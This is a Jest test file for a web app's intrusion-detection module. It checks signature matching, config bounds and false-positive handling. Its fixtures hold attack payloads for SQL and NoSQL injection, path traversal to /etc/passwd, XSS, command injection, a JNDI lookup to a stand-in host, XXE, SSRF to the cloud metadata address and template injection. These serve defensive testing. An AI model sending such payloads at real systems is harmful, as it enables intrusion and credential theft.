const {
    ATTACK_SIGNATURES,
    decodePercentEscapes,
    getIntrusionShieldConfig,
    scanRequestForAttackSignatures,
} = require('../security/intrusionDetector');

const requestWith = ({
    method = 'GET',
    path = '/api/products',
    originalUrl = path,
    headers = { 'user-agent': 'Mozilla/5.0' },
    body,
} = {}) => ({
    method,
    path,
    originalUrl,
    headers,
    body,
});

describe('intrusionDetector', () => {
    test('exposes one pattern per supported exploit category', () => {
        const categories = ATTACK_SIGNATURES.map((entry) => entry.category);
        expect(categories).toEqual(expect.arrayContaining([
            'path_traversal',
            'sql_injection',
            'nosql_injection',
            'cross_site_scripting',
            'command_injection',
            'jndi_lookup',
            'xml_external_entity',
            'server_side_request_forgery',
            'template_injection',
        ]));
    });

    test('enables the shield by default outside tests and allows explicit rollback', () => {
        expect(getIntrusionShieldConfig({ NODE_ENV: 'production' })).toMatchObject({
            enabled: true,
            strikeThreshold: 2,
            strikeWindowSeconds: 600,
            denyTtlSeconds: 1800,
        });
        expect(getIntrusionShieldConfig({ NODE_ENV: 'test' }).enabled).toBe(false);
        expect(getIntrusionShieldConfig({
            NODE_ENV: 'production',
            INTRUSION_SHIELD_ENABLED: 'false',
        }).enabled).toBe(false);
    });

    test('bounds configurable thresholds', () => {
        expect(getIntrusionShieldConfig({
            NODE_ENV: 'test',
            INTRUSION_SHIELD_ENABLED: 'true',
            INTRUSION_SHIELD_STRIKE_THRESHOLD: '999',
            INTRUSION_SHIELD_STRIKE_WINDOW_SECONDS: '1',
            INTRUSION_SHIELD_DENY_TTL_SECONDS: '999999',
        })).toEqual({
            enabled: true,
            strikeThreshold: 20,
            strikeWindowSeconds: 30,
            denyTtlSeconds: 86400,
        });
    });

    test.each([
        ['sql injection', {
            originalUrl: '/api/products?search=1%27%20UNION%20SELECT%20password%20FROM%20users--',
            path: '/api/products',
        }, 'sql_injection'],
        ['NoSQL injection', {
            originalUrl: '/api/products?price%5B%24ne%5D=0',
            path: '/api/products',
        }, 'nosql_injection'],
        ['path traversal', {
            originalUrl: '/api/uploads/..%2f..%2fetc%2fpasswd',
            path: '/api/uploads/..%2f..%2fetc%2fpasswd',
        }, 'path_traversal'],
        ['XSS probe', {
            originalUrl: '/api/products?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E',
            path: '/api/products',
        }, 'cross_site_scripting'],
        ['command injection', {
            originalUrl: '/api/products?q=%3Bcat%20%2Fetc%2Fpasswd',
            path: '/api/products',
        }, 'command_injection'],
        ['JNDI lookup', {
            headers: { 'user-agent': '${jndi:ldap://evil.example/a}' },
        }, 'jndi_lookup'],
        ['XXE payload', {
            method: 'POST',
            body: { xml: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>' },
        }, 'xml_external_entity'],
        ['SSRF metadata target', {
            originalUrl: '/api/uploads?source=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F',
            path: '/api/uploads',
        }, 'server_side_request_forgery'],
        ['template injection', {
            originalUrl: '/api/products?q=%7B%7B7*7%7D%7D',
            path: '/api/products',
        }, 'template_injection'],
        ['malicious path probe', {
            originalUrl: '/api/.git/config',
            path: '/api/.git/config',
        }, 'malicious_path_probe'],
        ['scanner user agent', {
            headers: { 'user-agent': 'sqlmap/1.8.2' },
        }, 'scanner_tool_user_agent'],
    ])('detects %s', (_label, input, expectedCategory) => {
        const result = scanRequestForAttackSignatures(requestWith(input));
        expect(result.matched).toBe(true);
        expect(result.categories).toContain(expectedCategory);
    });

    test('leaves exact honeypot paths to the cloaked honeypot middleware', () => {
        const result = scanRequestForAttackSignatures(requestWith({
            path: '/.env',
            originalUrl: '/.env',
        }));
        expect(result.matched).toBe(false);
        expect(result.categories).toEqual([]);
    });

    test('does not flag normal marketplace traffic', () => {
        const getRequest = requestWith({
            originalUrl: '/api/products?search=wireless%20headphones&minPrice=500',
            path: '/api/products',
            headers: {
                'user-agent': 'Mozilla/5.0',
                referer: 'https://aurapilot.vercel.app/products?category=electronics',
            },
        });
        expect(scanRequestForAttackSignatures(getRequest)).toEqual({
            matched: false,
            categories: [],
        });

        const postRequest = requestWith({
            method: 'POST',
            path: '/api/products',
            originalUrl: '/api/products',
            body: {
                title: "Men's cotton shirt",
                description: 'Soft & breathable; size L',
                price: 999,
                tags: ['shirt', 'cotton'],
            },
        });
        expect(scanRequestForAttackSignatures(postRequest)).toEqual({
            matched: false,
            categories: [],
        });

        const searchRequest = requestWith({
            originalUrl: '/api/products?search=union%20jack%20flag',
            path: '/api/products',
        });
        expect(scanRequestForAttackSignatures(searchRequest).matched).toBe(false);
    });

    test('decodes double-encoded and malformed percent escapes without throwing', () => {
        expect(decodePercentEscapes('%252e%252e%252f')).toBe('../');
        expect(decodePercentEscapes('%E0%A4%A')).toBe('%E0%A4%A');
    });
});
